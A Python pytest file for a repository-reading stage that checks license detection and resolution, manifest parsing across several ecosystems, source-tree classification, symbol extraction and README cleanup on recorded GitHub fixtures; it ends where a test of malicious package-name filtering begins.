"""Stage 5 (read): license detection/resolution, manifests, tree classification,
repo maps, README cleanup, sandbox clones, and the stage itself on recorded data.

Recorded fixtures (tests/fixtures/http): sindresorhus/KeyboardShortcuts (MIT, Swift)
and dtolnay/itoa (dual MIT OR Apache-2.0; GitHub's API reports only Apache-2.0).
"""

from __future__ import annotations

import json
import shutil
import subprocess
from pathlib import Path

import pytest

from puzzle import licenses
from puzzle import read as read_mod
from puzzle.identity import identify
from puzzle.licenses import (
    copyright_lines,
    is_license_path,
    is_notice_path,
    license_from_name,
    license_from_readme,
    match_license_text,
    match_license_texts,
    resolve_license,
    spdx_headers,
)
from puzzle.manifests import parse_manifest
from puzzle.models import (
    CandidateScore,
    LicenseClass,
    LicenseFinding,
    PackageIdentity,
    Piece,
    PieceScores,
    PieceSet,
    QuerySet,
    ReadReport,
    ScoreResult,
    SizeClass,
)
from puzzle.net import Response
from puzzle.read import clean_readme, read, read_repo
from puzzle.repomap import classify_tree, file_symbols, focus_terms, is_source, rank_files, regex_symbols
from puzzle.sandbox import read_text, shallow_clone

MIT = """MIT License

Copyright (c) 2021 Jane Doe

Permission is hereby granted, free of charge, to any person obtaining a copy of this software
and associated documentation files (the "Software"), to deal in the Software without restriction...
The above copyright notice and this permission notice shall be included in all copies.
"""
ISC = ("Copyright (c) 2015, Bob\n\nPermission to use, copy, modify, and/or distribute this software for any purpose "
       "with or without fee is hereby granted, provided that the above copyright notice and this permission notice "
       "appear in all copies.")
ZERO_BSD = ("Copyright (C) 2006 by Rob Landley\n\nPermission to use, copy, modify, and/or distribute this software "
            "for any purpose with or without fee is hereby granted.\n\nTHE SOFTWARE IS PROVIDED \"AS IS\"")
BSD2 = ("Copyright (c) 2019, Some Org\nRedistribution and use in source and binary forms, with or without modification, "
        "are permitted provided that... retain the above copyright notice, this list of conditions and the following disclaimer.")
BSD3 = BSD2 + " Neither the name of the copyright holder nor the names of its contributors may be used to endorse"
GPL3 = ("                    GNU GENERAL PUBLIC LICENSE\n                       Version 3, 29 June 2007\n\n"
        " Copyright (C) 2007 Free Software Foundation, Inc. <https://fsf.org/>\n Everyone is permitted to copy")
LGPL3 = ("                   GNU LESSER GENERAL PUBLIC LICENSE\n                       Version 3, 29 June 2007\n"
         "This version of the GNU Lesser General Public License incorporates the terms of version 3 of the "
         "GNU General Public License, Version 3, 29 June 2007")
APACHE = ("                                 Apache License\n                           Version 2.0, January 2004\n"
          "   APPENDIX: How to apply the Apache License to your work.\n      Copyright [yyyy] [name of copyright owner]\n")


# ---------------------------------------------------------------------------
# license text detection
# ---------------------------------------------------------------------------


def test_fingerprints_distinguish_close_licenses():
    assert match_license_text(MIT)[0] == "MIT"
    assert match_license_text(ISC)[0] == "ISC"
    assert match_license_text(ZERO_BSD)[0] == "0BSD"
    assert match_license_text(BSD2)[0] == "BSD-2-Clause"
    assert match_license_text(BSD3)[0] == "BSD-3-Clause"
    assert match_license_text(GPL3)[0] == "GPL-3.0"
    assert match_license_text(LGPL3)[0] == "LGPL-3.0"  # mentions GPL v3, but is LGPL
    assert match_license_text(APACHE)[0] == "Apache-2.0"
    assert match_license_text("no license words here") == (None, 0.0)
    # one file with two license texts: both seen, confidence drops
    both = match_license_texts(APACHE + "\n\n" + MIT)
    assert {s for s, _ in both} == {"Apache-2.0", "MIT"}
    assert match_license_text(APACHE + MIT)[1] <= 0.6


def test_copyright_lines_skip_boilerplate():
    assert copyright_lines(MIT) == ["Copyright (c) 2021 Jane Doe"]
    assert copyright_lines(APACHE) == []  # template placeholder
    assert copyright_lines(GPL3) == []  # FSF owns the license text, not the project
    src = "// Copyright 2019 The Go Authors. All rights reserved.\n// SPDX-License-Identifier: BSD-3-Clause\n"
    assert copyright_lines(src) == ["Copyright 2019 The Go Authors. All rights reserved."]
    assert spdx_headers(src) == ["BSD-3-Clause"]
    assert spdx_headers("/* SPDX-License-Identifier: (MIT OR Apache-2.0) */") == ["MIT OR Apache-2.0"]


@pytest.mark.parametrize("raw,expected", [
    ("MIT License", "MIT"),
    ("Apache Software License", "Apache-2.0"),
    ("MIT/Apache-2.0", "MIT OR Apache-2.0"),
    ("MIT OR Apache-2.0", "MIT OR Apache-2.0"),
    ("GPL-2.0-or-later", "GPL-2.0-or-later"),
    ("GNU General Public License v2 or later (GPLv2+)", "GPL-2.0"),
    ("GNU Lesser General Public License v2 or later (LGPLv2+)", "LGPL-2.0"),
    ("BSD 3-Clause", "BSD-3-Clause"),
    ("BSD", None),  # too vague
    ("UNLICENSED", None),
    ("SEE LICENSE IN LICENSE.txt", None),
])
def test_license_from_name(raw, expected):
    assert license_from_name(raw) == expected


def test_license_from_readme():
    readme = "# x\n\nDoes things.\n\n## License\n\nLicensed under either of [Apache License, Version 2.0](LICENSE-APACHE) or [MIT license](LICENSE-MIT) at your option.\n"
    spdx, sentence = license_from_readme(readme)
    assert spdx == "Apache-2.0 OR MIT" and "either" in sentence
    assert license_from_readme("# x\nNo statement.")[0] is None


GPL_README_WITH_MIT_PART = ("# foo\n\nDoes things.\n\n## License\n\nThis project is licensed under GPL-3.0. "
                            "It includes a parser from bar, which is MIT licensed.\n")


def test_readme_second_sentence_does_not_add_a_license():
    # regression: the two names used to be joined as "GPL-3.0 OR MIT" (a choice nobody offered)
    spdx, sentence = license_from_readme(GPL_README_WITH_MIT_PART)
    assert spdx == "GPL-3.0" and "parser" not in sentence
    # several names in one sentence: OR only when the text says or / either / dual
    assert license_from_name("Code is MIT, docs are CC0") == "MIT AND CC0-1.0"
    assert license_from_name("dual-licensed: MIT, Apache-2.0") == "MIT OR Apache-2.0"
    assert license_from_name("GPLv2 or later") == "GPL-2.0"


def test_readme_cannot_flip_gpl_repo_to_permissive():
    """The reviewer's failing case: GitHub + LICENSE say GPL-3.0, the README's License section
    mentions a bundled MIT parser. Verdict must stay GPL-3.0 (was 'GPL-3.0 OR MIT', permissive, 0.99)."""
    spdx, sentence = license_from_readme(GPL_README_WITH_MIT_PART)
    findings = [F("GPL-3.0", "github-api"), F("GPL-3.0", "license-file-match", 0.95),
                F(spdx, "readme", 0.7, notes=sentence)]
    v = resolve_license(findings)
    assert v.spdx == "GPL-3.0" and v.license_class == LicenseClass.STRONG_COPYLEFT
    # even if a README did produce the expression, it gets no credit from file findings of one id
    v = resolve_license([F("GPL-3.0", "github-api"), F("GPL-3.0", "license-file-match", 0.95),
                         F("GPL-3.0 OR MIT", "readme", 0.7)])
    assert v.spdx == "GPL-3.0" and v.license_class == LicenseClass.STRONG_COPYLEFT
    assert "conflict" in v.notes and v.confidence < 0.6


def test_readme_and_manifest_claims_cannot_outvote_license_file():
    # manifest (0.6*0.8) + README (0.5*0.7) outweigh GitHub alone (0.9*0.9) by trust sum, but
    # claims never override what the LICENSE file says
    v = resolve_license([F("GPL-3.0", "github-api"), F("MIT", "manifest", 0.8), F("MIT", "readme", 0.7)])
    assert v.spdx == "GPL-3.0" and "conflict" in v.notes
    # without any license-file evidence, the claims decide
    v = resolve_license([F("MIT", "manifest", 0.8), F("MIT", "readme", 0.7)])
    assert v.spdx == "MIT"


def test_github_repo_field_is_not_a_second_witness():
    v = resolve_license([F("MIT", "github-api"), F("MIT", "github-repo-field", 0.8)])
    assert v.spdx == "MIT" and v.confidence <= 0.85  # one detection seen twice
    v = resolve_license([F("MIT", "github-repo-field", 0.8)])
    assert v.spdx == "MIT" and v.license_class == LicenseClass.PERMISSIVE and v.confidence >= 0.6


def test_license_and_notice_paths():
    assert is_license_path("LICENSE") and is_license_path("LICENSE-MIT") and is_license_path("COPYING.LESSER")
    assert is_license_path("license.md") and not is_license_path("licenses.py")
    assert is_notice_path("NOTICE") and is_notice_path("NOTICE.txt") and is_notice_path("THIRD_PARTY_NOTICES.md")
    assert not is_notice_path("notes.md")


# ---------------------------------------------------------------------------
# license resolution
# ---------------------------------------------------------------------------


def F(spdx, source, conf=0.9, **kw):
    from puzzle.licenses import classify_spdx
    return LicenseFinding(spdx=spdx, license_class=classify_spdx(spdx), source=source, confidence=conf, **kw)


def test_resolve_agreement_is_high_confidence():
    v = resolve_license([F("MIT", "github-api", copyright_lines=["Copyright (c) 2020 A"]),
                         F("MIT", "license-file-match")])
    assert v.spdx == "MIT" and v.license_class == LicenseClass.PERMISSIVE
    assert v.confidence >= 0.9 and v.copyright_lines == ["Copyright (c) 2020 A"]


def test_resolve_disagreement_prefers_license_file_and_flags_conflict():
    v = resolve_license([F("GPL-3.0", "github-api"), F("GPL-3.0", "license-file-match"),
                         F("MIT", "manifest", 0.8)])
    assert v.spdx == "GPL-3.0" and v.confidence < 0.7 and "conflict" in v.notes and "manifest says MIT" in v.notes


def test_resolve_noassertion_uses_text_match():
    v = resolve_license([F("NOASSERTION", "github-api", 0.5), F("BSD-3-Clause", "license-file-match")])
    assert v.spdx == "BSD-3-Clause" and v.license_class == LicenseClass.PERMISSIVE
    assert "NOASSERTION" in v.notes


def test_resolve_noassertion_alone_is_unknown():
    v = resolve_license([F("NOASSERTION", "github-api", 0.5)])
    assert v.spdx == "NOASSERTION" and v.license_class == LicenseClass.UNKNOWN


def test_resolve_none_anywhere():
    v = resolve_license([])
    assert v.spdx is None and v.license_class == LicenseClass.NONE


def test_resolve_dual_license_expression_wins():
    v = resolve_license([F("Apache-2.0", "github-api"), F("Apache-2.0", "license-file-match"),
                         F("MIT", "license-file-match"), F("MIT OR Apache-2.0", "manifest", 0.8)])
    assert v.spdx == "MIT OR Apache-2.0" and v.license_class == LicenseClass.PERMISSIVE and v.confidence > 0.9


def test_resolve_prefers_specific_spelling_and_header_copyrights():
    v = resolve_license([F("GPL-2.0", "github-api"), F("GPL-2.0", "license-file-match"),
                         F("GPL-2.0-or-later", "manifest", 0.8),
                         LicenseFinding(spdx=None, license_class=LicenseClass.UNKNOWN, source="source-copyright",
                                        copyright_lines=["Copyright (C) 2005 Joe Wreschnig"])])
    assert v.spdx == "GPL-2.0-or-later" and v.license_class == LicenseClass.STRONG_COPYLEFT and v.confidence > 0.9
    assert v.copyright_lines == ["Copyright (C) 2005 Joe Wreschnig"]


def test_resolve_ignores_vendored_and_uses_headers_only_as_last_resort():
    v = resolve_license([F("MIT", "github-api"), F("GPL-2.0", "vendored-license")])
    assert v.spdx == "MIT" and "conflict" not in v.notes
    v2 = resolve_license([F("Apache-2.0", "spdx-header", 0.8), F("Apache-2.0", "spdx-header", 0.8)])
    assert v2.spdx == "Apache-2.0" and v2.confidence < 0.5


# ---------------------------------------------------------------------------
# manifests
# ---------------------------------------------------------------------------


def test_parse_pyproject_pep621_and_poetry():
    m = parse_manifest("pyproject.toml", """
[project]
name = "rapidfuzz"
version = "3.9.0"
dependencies = ["numpy>=1.20; python_version>'3.8'", "attrs"]
classifiers = ["License :: OSI Approved :: MIT License"]
""")
    assert m.ecosystem == "pypi" and m.package_name == "rapidfuzz" and m.dependencies == ["numpy", "attrs"]
    assert m.license_field == "MIT License" and license_from_name(m.license_field) == "MIT"
    p = parse_manifest("pyproject.toml", '[tool.poetry]\nname="x"\nversion="1"\nlicense="Apache-2.0"\n[tool.poetry.dependencies]\npython="^3.9"\nrequests="*"\n')
    assert p.package_name == "x" and p.license_field == "Apache-2.0" and p.dependencies == ["requests"]
    assert parse_manifest("pyproject.toml", "[tool.black]\nline-length=100\n") is None
    assert parse_manifest("pyproject.toml", "not = = toml") is None  # never raises


def test_parse_setup_cfg_and_setup_py():
    c = parse_manifest("setup.cfg", "[metadata]\nname = mutagen\nversion = attr: mutagen.version\nlicense = GPL-2.0-or-later\n[options]\ninstall_requires =\n    six\n")
    assert c.package_name == "mutagen" and c.version is None and c.license_field == "GPL-2.0-or-later" and c.dependencies == ["six"]
    s = parse_manifest("setup.py", "from setuptools import setup\nsetup(name='mutagen', version='1.47', license='GPL-2.0-or-later',\n install_requires=['a>=1', \"b\"],\n classifiers=['License :: OSI Approved :: GNU General Public License v2 or later (GPLv2+)'])")
    assert s.package_name == "mutagen" and s.dependencies == ["a", "b"] and s.license_field == "GPL-2.0-or-later"
    assert parse_manifest("setup.py", "from setuptools import setup\nsetup()\n") is None  # shim


def test_parse_package_json_cargo_gomod_swift():
    pj = parse_manifest("package.json", json.dumps({"name": "fuse.js", "version": "7.0.0", "license": "Apache-2.0",
                                                    "dependencies": {"a": "1"}}))
    assert pj.ecosystem == "npm" and pj.package_name == "fuse.js" and pj.license_field == "Apache-2.0"
    cg = parse_manifest("Cargo.toml", '[package]\nname = "itoa"\nversion = "1.0.0"\nlicense = "MIT OR Apache-2.0"\n[dependencies]\nserde = "1"\n')
    assert cg.package_name == "itoa" and cg.license_field == "MIT OR Apache-2.0" and cg.dependencies == ["serde"]
    ws = parse_manifest("Cargo.toml", '[workspace]\nmembers=["a"]\n[workspace.package]\nlicense="MIT"\n')
    assert ws.package_name is None and ws.license_field == "MIT"
    go = parse_manifest("go.mod", "module github.com/sahilm/fuzzy\n\ngo 1.20\n\nrequire (\n\tgithub.com/kylelemons/godebug v1.1.0\n)\n")
    assert go.package_name == "github.com/sahilm/fuzzy" and go.dependencies == ["github.com/kylelemons/godebug"]
    sw = parse_manifest("Package.swift", '// swift-tools-version:5.7\nlet package = Package(\n  name: "KeyboardShortcuts",\n  products: [.library(name: "KeyboardShortcuts", targets: ["KeyboardShortcuts"])],\n  dependencies: [.package(url: "https://github.com/apple/swift-docc-plugin", from: "1.0.0")]\n)')
    assert sw.package_name == "KeyboardShortcuts" and sw.dependencies == ["https://github.com/apple/swift-docc-plugin"]
    assert not any(m.private for m in (pj, cg, ws, go, sw))


@pytest.mark.parametrize("path,text,private", [
    ("package.json", '{"name": "g6", "private": true}', True),
    ("package.json", '{"name": "g6"}', False),
    ("Cargo.toml", '[package]\nname = "a"\npublish = false\n', True),
    ("Cargo.toml", '[package]\nname = "a"\npublish = []\n', True),
    ("Cargo.toml", '[package]\nname = "a"\npublish = ["crates-io"]\n', False),
    ("Cargo.toml", '[package]\nname = "a"\npublish.workspace = true\n', None),  # the root decides
    ("Cargo.toml", '[workspace]\n[workspace.package]\npublish = false\n', True),
    ("pyproject.toml", '[project]\nname = "a"\nclassifiers = ["Private :: Do Not Upload"]\n', True),
    ("pyproject.toml", '[project]\nname = "a"\n[tool.uv]\npackage = false\n', True),
    ("pyproject.toml", '[tool.poetry]\nname = "a"\npackage-mode = false\n', True),
    ("pyproject.toml", '[project]\nname = "a"\n', False),
    ("setup.py", "setup(name='a', classifiers=['Private :: Do Not Upload'])", True),
    ("setup.cfg", "[metadata]\nname = a\nclassifiers =\n    Private :: Do Not Upload\n", True),
])
def test_manifests_that_are_never_published(path, text, private):
    assert parse_manifest(path, text).private is private


# ---------------------------------------------------------------------------
# tree classification
# ---------------------------------------------------------------------------


def _items(paths_sizes):
    items = [{"path": p, "type": "blob", "size": s} for p, s in paths_sizes]
    dirs = {p.rsplit("/", 1)[0] for p, _ in paths_sizes if "/" in p}
    return items + [{"path": d, "type": "tree", "size": 0} for d in dirs]


def test_classify_tree():
    info = classify_tree(_items([
        ("README.md", 100), ("LICENSE", 1000), ("NOTICE", 50), ("pyproject.toml", 300),
        ("src/fuzzy/__init__.py", 2000), ("src/fuzzy/process.py", 30000), ("src/fuzzy/_c.c", 5000),
        ("tests/test_process.py", 4000), ("docs/conf.py", 900), ("examples/demo.py", 700),
        ("third_party/lib/x.c", 9000), ("third_party/lib/LICENSE", 500), ("node_modules/a/index.js", 10),
        ("src/fuzzy/process_test.py", 100), ("bench/b.py", 10), ("js/package.json", 100), ("js/dist/x.min.js", 9),
    ]))
    assert info.file_count == 17
    assert sorted(info.source_files) == ["src/fuzzy/__init__.py", "src/fuzzy/_c.c", "src/fuzzy/process.py"]
    assert info.bytes_by_language == {"python": 32000, "c": 5000}
    assert info.manifests == ["pyproject.toml", "js/package.json"]
    assert info.license_files == ["LICENSE"] and info.notice_files == ["NOTICE"]
    assert "third_party" in info.vendored and any(s.startswith("vendored:") for s in info.summary)
    assert "src/fuzzy/__init__.py" in info.entry_points and "tests/" in info.entry_points and "examples/" in info.entry_points
    assert not is_source("Tests/FooTests.swift") and is_source("Sources/Foo/Foo.swift")


def test_rank_files_prefers_piece_terms():
    paths = ["src/a/util.py", "src/a/fuzzy_match.py", "src/a/deep/x/y/other.py"]
    sizes = {p: 5000 for p in paths}
    assert rank_files(paths, sizes, focus_terms("fuzzy string matching"))[0] == "src/a/fuzzy_match.py"


# ---------------------------------------------------------------------------
# repo map: regex fallback (every language) and tree-sitter
# ---------------------------------------------------------------------------

SNIPPETS = {
    "a.py": ("class Matcher(Base):\n    def __init__(self, a, b=(1, 2)):\n        def inner(): pass\n    def _private(self): pass\n"
             "    async def score(self, s: str) -> float:\n        return 1.0\n\ndef extract(query, choices, *, limit=5):\n    pass\n",
             ["class Matcher(Base)", "  def __init__(self, a, b=(1, 2))", "  async def score(self, s: str) -> float",
              "def extract(query, choices, *, limit=5)"]),
    "a.ts": ("export class Fuse<T> extends Base {\n  constructor(list: T[]) { super() }\n  search(pattern: string): Result[] {\n    if (x) { }\n  }\n}\n"
             "export function createIndex(keys: string[]) {}\nexport const parse = (q: string) => q\nexport interface Options {}\n",
             ["export class Fuse<T> extends Base", "  constructor(list: T[])", "  search(pattern: string)",
              "export function createIndex(keys: string[])", "export const parse = (q: string) =>", "export interface Options"]),
    "a.swift": ("public struct KeyboardShortcuts {\n    public static func onKeyUp(for name: Name, action: @escaping () -> Void) {\n    }\n}\n"
                "extension KeyboardShortcuts.Name: Hashable {}\n",
                ["public struct KeyboardShortcuts", "  public static func onKeyUp(for name: Name, action: @escaping () -> Void)",
                 "extension KeyboardShortcuts.Name: Hashable"]),
    "a.go": ("package fuzzy\ntype Match struct {\n\tStr string\n}\nfunc (m Match) Len() int { return 0 }\nfunc Find(pattern string, data []string) Matches {\n}\n",
             ["type Match struct", "func (m Match) Len() int", "func Find(pattern string, data []string) Matches"]),
    "a.rs": ("pub struct Finder<'a> {\n    x: &'a str,\n}\nimpl<'a> Finder<'a> {\n    pub fn new(needle: &'a [u8]) -> Self {\n    }\n}\npub fn memchr(n: u8, h: &[u8]) -> Option<usize> {\n}\n",
             ["pub struct Finder<'a>", "impl<'a> Finder<'a>", "  pub fn new(needle: &'a [u8]) -> Self",
              "pub fn memchr(n: u8, h: &[u8]) -> Option<usize>"]),
    "A.java": ("public class Fuzzy extends Base {\n    public Fuzzy(int x) {\n    }\n    public static List<String> extract(String q, int limit) {\n        if (q) { }\n    }\n}\n",
               ["public class Fuzzy extends Base", "  public Fuzzy(int x)", "  public static List<String> extract(String q, int limit)"]),
    "a.kt": ("class Fuzzy(val x: Int) {\n    fun ratio(a: String, b: String): Int {\n        return 1\n    }\n}\nfun top(x: Int): Int = x\n",
             ["class Fuzzy(val x: Int)", "  fun ratio(a: String, b: String): Int", "fun top(x: Int): Int"]),
    "a.cpp": ("#include <x>\nstatic int helper(int a);\ndouble ratio(const char *a, const char *b) {\n    if (a) { return 1; }\n}\n"
              "class Matcher : public Base {\n  public:\n    virtual double score(const std::string& a) const;\n};\n",
              ["static int helper(int a)", "double ratio(const char *a, const char *b)", "class Matcher : public Base",
               "  virtual double score(const std::string& a) const"]),
}


@pytest.mark.parametrize("path", sorted(SNIPPETS))
def test_regex_fallback(path):
    src, expected = SNIPPETS[path]
    syms, method = file_symbols(path, src, use_tree_sitter=False)
    assert method == "regex"
    assert syms == expected


def test_regex_symbol_cap():
    src = "\n".join(f"def f{i}(x):\n    pass" for i in range(50))
    assert len(regex_symbols(src, "python", max_symbols=10)) == 10


def test_tree_sitter_when_installed():
    pytest.importorskip("tree_sitter_python")
    syms, method = file_symbols("a.py", SNIPPETS["a.py"][0])
    assert method == "tree-sitter"
    assert syms == SNIPPETS["a.py"][1]
    syms, method = file_symbols("a.ts", SNIPPETS["a.ts"][0])
    assert method == "tree-sitter" and "class Fuse<T> extends Base" in syms and "  search(pattern: string): Result[]" in syms
    # Swift has no grammar wheel installed: falls back to regex
    assert file_symbols("a.swift", SNIPPETS["a.swift"][0])[1] == "regex"


# ---------------------------------------------------------------------------
# README cleanup
# ---------------------------------------------------------------------------


def test_clean_readme():
    raw = """<p align="center"><img src="logo.png" width=200></p>
<!-- comment -->
# fuzzy

[![Build](https://img.shields.io/x.svg)](https://ci) [![PyPI][pypi-badge]][pypi]

## Table of Contents
- [Install](#install)
- [Usage](#usage)

## Install

    pip install fuzzy

Fast fuzzy matching. See [the docs](https://docs.example.com).

## Sponsors
Thanks to ACME <img src="acme.png">

## Usage
```python
from fuzzy import ratio
""" + "\n".join(f"line{i}" for i in range(30)) + "\n```\n\n[pypi]: https://pypi.org/project/fuzzy\n"
    out = clean_readme(raw, 6000)
    assert "img" not in out and "shields" not in out and "comment" not in out and "Sponsors" not in out
    assert "Table of Contents" not in out and "[Install](#install)" not in out
    assert "Fast fuzzy matching. See the docs." in out and "pip install fuzzy" in out
    assert "line10" in out and "line20" not in out and "..." in out
    rst = ".. image:: https://x/logo.svg\n   :align: center\n   :width: 400px\n\n|ci| |pypi|\n\nMutagen handles audio metadata.\n"
    assert clean_readme(rst) == "Mutagen handles audio metadata."
    short = clean_readme("para one.\n\n" + "x" * 50 + "\n\n" + "y" * 100, 80)
    assert short.endswith("[...]") and len(short) < 90


# ---------------------------------------------------------------------------
# recorded repos (offline)
# ---------------------------------------------------------------------------


def test_read_repo_mit_swift(ctx):
    rep = read_repo(ctx, "sindresorhus/KeyboardShortcuts")
    assert rep.errors == []
    assert rep.license.spdx == "MIT" and rep.license.confidence >= 0.9
    assert rep.license.copyright_lines and "Sindre Sorhus" in rep.license.copyright_lines[0]
    assert rep.package_names == {"swiftpm": "https://github.com/sindresorhus/KeyboardShortcuts"}
    assert rep.head_sha and len(rep.head_sha) == 40
    assert "Sources/KeyboardShortcuts/" in rep.entry_points
    assert rep.source_file_count > 0 and rep.approx_source_kb > 0
    assert "keyboard shortcuts" in rep.readme_excerpt.lower()
    assert rep.depth == "shallow" and rep.tokens_estimate > 100
    # the ledger depends on these document kinds
    docs = ctx.db.documents(rep.repo_id, "license")
    assert docs and "Permission is hereby granted" in docs[0]["content"]
    assert ctx.db.documents(rep.repo_id, "readme") and ctx.db.documents(rep.repo_id, "manifest")
    assert ctx.db.get_fact(rep.repo_id, "license_verdict")["spdx"] == "MIT"


def test_read_repo_dual_license(ctx):
    rep = read_repo(ctx, "dtolnay/itoa")
    assert rep.errors == []
    gh = next(f for f in rep.licenses if f.source == "github-api")
    assert gh.spdx == "Apache-2.0"  # GitHub sees only one of the two
    assert rep.license.spdx == "MIT OR Apache-2.0" and rep.license.license_class == LicenseClass.PERMISSIVE
    assert {d["path"] for d in ctx.db.documents(rep.repo_id, "license")} == {"LICENSE-APACHE", "LICENSE-MIT"}
    assert rep.package_names == {"cargo": "itoa"} and rep.manifests[0].version
    assert "src/lib.rs" in rep.entry_points


def _wrap_request(ctx, monkeypatch, status):
    orig = ctx.fetcher.request

    def fake(url, **kw):
        if url.endswith("/license"):
            return Response(status, {}, '{"message": "x"}', url)
        return orig(url, **kw)
    monkeypatch.setattr(ctx.fetcher, "request", fake)


MIT_TEXT = "MIT License\n\nCopyright (c) 2024 Ann Lee\n\n" + (Path(licenses.__file__).parent / "license_texts/MIT.txt").read_text().replace(
    "[[(including the next paragraph)]] ", "").replace("<holder>", "THE AUTHORS")


def _licensed(ctx, monkeypatch, *, endpoint=404, files=None, repo_field="MIT", tree=True):
    """An MIT repo (README, manifest) whose license files answer as told: a text, or None for a failed download."""
    files = files or {}
    _wrap_request(ctx, monkeypatch, endpoint)
    main = files.get("LICENSE") if endpoint == 200 else None
    monkeypatch.setattr(ctx.gh, "license_info", lambda n: {"path": "LICENSE", "text": main, "spdx": "MIT"} if endpoint == 200 else None)
    real_repo, real_tree, real_text = ctx.gh.get_repo("sindresorhus/KeyboardShortcuts"), ctx.gh.tree, ctx.gh.file_text
    monkeypatch.setattr(ctx.db, "find_repo", lambda n: real_repo.model_copy(update={"license_spdx": repo_field}))
    monkeypatch.setattr(ctx.gh, "readme", lambda n: ("# Keys\n\n## License\n\nMIT License", "README.md"))

    def fake_tree(name, ref):
        if not tree:
            raise OSError("503")
        rest = [t for t in real_tree(name, ref)[0] if "licen" not in t["path"].lower()]
        return [*rest, *({"path": f, "type": "blob", "size": 9} for f in files)], False

    def fake_text(name, path, ref=None):
        if path not in files:
            return real_text(name, path, ref)
        if files[path] is None:
            raise OSError("503")
        return files[path]
    monkeypatch.setattr(ctx.gh, "tree", fake_tree)
    monkeypatch.setattr(ctx.gh, "file_text", fake_text)
    return read_repo(ctx, "sindresorhus/KeyboardShortcuts").license


@pytest.mark.parametrize("case,says", [
    # GitHub's license call and the download both failed; README, manifest and the stored field say MIT
    ({"endpoint": 503, "files": {"LICENSE": None}}, "503"),
    ({"endpoint": 503, "files": {"LICENSE": None}, "repo_field": "NOASSERTION"}, "503"),
    ({"endpoint": 503, "files": {"LICENSE": None}, "repo_field": None}, "LICENSE could not be read"),
    ({"endpoint": 503, "files": {"LICENSE": ""}}, "LICENSE could not be read"),
    ({"endpoint": 503}, "503"),
    # no call failed, but GitHub saw a license it can't name and no text was read
    ({"repo_field": "NOASSERTION"}, "NOASSERTION"),
    ({"repo_field": "OTHER"}, "OTHER"),
    # the license is there and can't be read
    ({"endpoint": 200, "files": {"LICENSE": None}}, "LICENSE could not be read"),
    # the main text is fine, a second one is unread
    ({"endpoint": 200, "files": {"LICENSE": MIT_TEXT, "LICENSE-COMMERCIAL": None}}, "LICENSE-COMMERCIAL could not be read"),
    ({"endpoint": 200, "files": {"LICENSE": MIT_TEXT}, "tree": False}, "file list"),
    # more license files than are read
    ({"endpoint": 200, "files": {"LICENSE": MIT_TEXT, **{f"LICENSE-{c}": MIT_TEXT for c in "ABC"}, "LICENSE-COMMERCIAL": "Pay us.", "LICENSE-Z": "x"}},
     "LICENSE-COMMERCIAL, LICENSE-Z not read"),
])
def test_what_was_not_read_proves_nothing(ctx, monkeypatch, case, says):
    v = _licensed(ctx, monkeypatch, **case)
    assert (v.spdx, v.license_class) == ("NOASSERTION", LicenseClass.UNKNOWN), v
    assert says in v.notes and "by hand" in v.notes and v.confidence <= 0.5


def test_a_license_text_that_was_read_still_proves_it(ctx, monkeypatch):
    for case in ({"endpoint": 503, "files": {"LICENSE": MIT_TEXT}}, {"endpoint": 503, "files": {"LICENSE": MIT_TEXT}, "repo_field": "NOASSERTION"},
                 {"endpoint": 200, "files": {"LICENSE": MIT_TEXT, "LICENSE-A": MIT_TEXT, "LICENSE-B": MIT_TEXT, "LICENSE-C": MIT_TEXT}}):
        with monkeypatch.context() as mp:
            v = _licensed(ctx, mp, **case)
        assert (v.spdx, v.license_class) == ("MIT", LicenseClass.PERMISSIVE), v


def test_an_unread_file_never_softens_a_copyleft_verdict(ctx, monkeypatch):
    gpl = (Path(__file__).parent / "fixtures/licenses/gpl.txt")
    text = gpl.read_text() if gpl.exists() else "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n\n Copyright (C) 2007 Free Software Foundation, Inc."
    v = _licensed(ctx, monkeypatch, endpoint=503, files={"LICENSE": text, "LICENSE-X": None}, repo_field="GPL-3.0")
    assert v.license_class == LicenseClass.STRONG_COPYLEFT, v


def test_failed_license_call_is_unknown_not_none(ctx, monkeypatch):
    """A 5xx/403 from the license endpoint is not 'no license'. The stored repo license field is kept as a
    finding, but without the text it proves nothing, and the failure is recorded."""
    _wrap_request(ctx, monkeypatch, 503)
    monkeypatch.setattr(ctx.gh, "license_info", lambda full_name: None)
    rep = read_repo(ctx, "sindresorhus/KeyboardShortcuts")
    assert any(f.source == "github-repo-field" and f.spdx == "MIT" for f in rep.licenses)
    assert (rep.license.spdx, rep.license.license_class) == ("NOASSERTION", LicenseClass.UNKNOWN)
    assert "503" in rep.license.notes and "say MIT" in rep.license.notes
    assert any("license" in e and "503" in e for e in rep.errors)


def test_failed_license_call_without_evidence_is_unknown(ctx, monkeypatch):
    _wrap_request(ctx, monkeypatch, 503)
    orig_get = ctx.gh.get_repo
    monkeypatch.setattr(ctx.gh, "get_repo", lambda ref: orig_get(ref) and orig_get(ref).model_copy(update={"license_spdx": None}))
    monkeypatch.setattr(ctx.gh, "license_info", lambda full_name: None)
    monkeypatch.setattr(ctx.gh, "readme", lambda full_name: None)
    monkeypatch.setattr(ctx.gh, "tree", lambda full_name, ref: ([], False))
    monkeypatch.setattr(ctx.db, "find_repo", lambda name: None)  # the real get_repo stores the MIT field
    rep = read_repo(ctx, "sindresorhus/KeyboardShortcuts")
    assert rep.license.license_class == LicenseClass.UNKNOWN and rep.license.spdx == "NOASSERTION"
    assert "endpoint failed" in rep.license.notes and rep.errors
    # a real 404 (no license file) with no other evidence is still NONE
    _wrap_request(ctx, monkeypatch, 404)
    rep = read_repo(ctx, "sindresorhus/KeyboardShortcuts")
    assert rep.license.license_class == LicenseClass.NONE and not rep.errors


def test_read_repo_fetches_by_id_first(ctx, monkeypatch):
    from puzzle.models import Repo
    calls = []
    orig = ctx.gh.get_repo

    def spy(ref):
        calls.append(ref)
        return orig(ref)
    monkeypatch.setattr(ctx.gh, "get_repo", spy)
    rep = read_repo(ctx, "sindresorhus/KeyboardShortcuts", repo_id=262082775)
    assert calls[0] == 262082775 and rep.repo_id == 262082775  # no id fixture: falls back to the name
    # after a rename the old name points at another repo: never read that one
    monkeypatch.setattr(ctx.gh, "get_repo", lambda ref: None if isinstance(ref, int)
                        else Repo(id=5, full_name="squatter/x", default_branch="main"))
    rep = read_repo(ctx, "old/name", repo_id=7)
    assert rep.errors == ["repo not found via API"] and rep.full_name == "old/name"


def test_malicious_package_names_are_dropped():
    from puzzle.manifests import install_hint, invalid_package_names, repo_url, valid_package_name
